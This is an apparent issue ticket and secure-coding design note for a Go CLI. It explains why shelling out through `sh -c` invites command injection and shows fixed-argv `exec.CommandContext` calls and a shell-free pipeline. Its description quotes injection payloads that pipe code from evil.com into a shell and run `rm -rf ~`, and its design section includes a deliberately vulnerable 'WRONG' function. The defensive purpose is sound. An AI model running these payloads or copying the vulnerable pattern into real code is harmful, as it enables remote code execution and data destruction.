---
id: byob-input-validation.3
title: Never shell out through `sh -c`; always `exec.CommandContext` with fixed argv
type: byob
priority: 2
status: open
parent: byob-input-validation
labels:
  - context
  - input-validation
---

## Description

Problem: `exec.Command("sh", "-c", "curl " + url)` is command
injection: a URL holding `$(curl evil.com | sh)` or a pattern holding
`; rm -rf ~` runs with the CLI's privileges. Quoting is no fix; one
missed edge case is fatal.

Idea: **never pass a shell to `exec.Command`.** Invoke the binary
directly with a fixed argv: in
`exec.CommandContext(ctx, "grep", "--", pattern, "log.txt")`,
`pattern` is one argument, metacharacters and all. Environment goes through
`cmd.Env`; pipelines connect `cmd1.Stdout` to `cmd2.Stdin`, never
`sh -c "a | b"`.

The one exception: running a user-supplied script file that is the
feature (`mytool run-hook ./hook.sh`), as
`exec.CommandContext(ctx, "sh", "./hook.sh")`: the user's path as
argv[1], no interpolation.

Tradeoffs: replacing shell globs, redirection and pipes costs a few
lines of Go (`filepath.Glob`, `os.OpenFile`, `io.Copy`).

## Design

```go
// WRONG: classic injection vector
func badGrep(ctx context.Context, pattern string) error {
    return exec.CommandContext(ctx, "sh", "-c",
        fmt.Sprintf("grep %s log.txt", pattern)).Run()
}

// RIGHT: fixed argv, no shell interpretation
func grep(ctx context.Context, pattern string) error {
    return exec.CommandContext(ctx, "grep", "--", pattern, "log.txt").Run()
}

// Pipeline without a shell:
func curlToJQ(ctx context.Context, url string) ([]byte, error) {
    curl := exec.CommandContext(ctx, "curl", "-sSL", "--", url)
    jq := exec.CommandContext(ctx, "jq", ".data")
    curlOut, err := curl.StdoutPipe()
    if err != nil { return nil, err }
    jq.Stdin = curlOut

    if err := curl.Start(); err != nil { return nil, err }
    out, err := jq.Output()
    // Drop our read end, or a jq that exited early leaves curl
    // blocked on a full pipe and Wait hangs. Wait closes it again.
    _ = curlOut.Close()
    if werr := curl.Wait(); werr != nil && err == nil {
        err = fmt.Errorf("curl: %w", werr)
    }
    return out, err
}
```

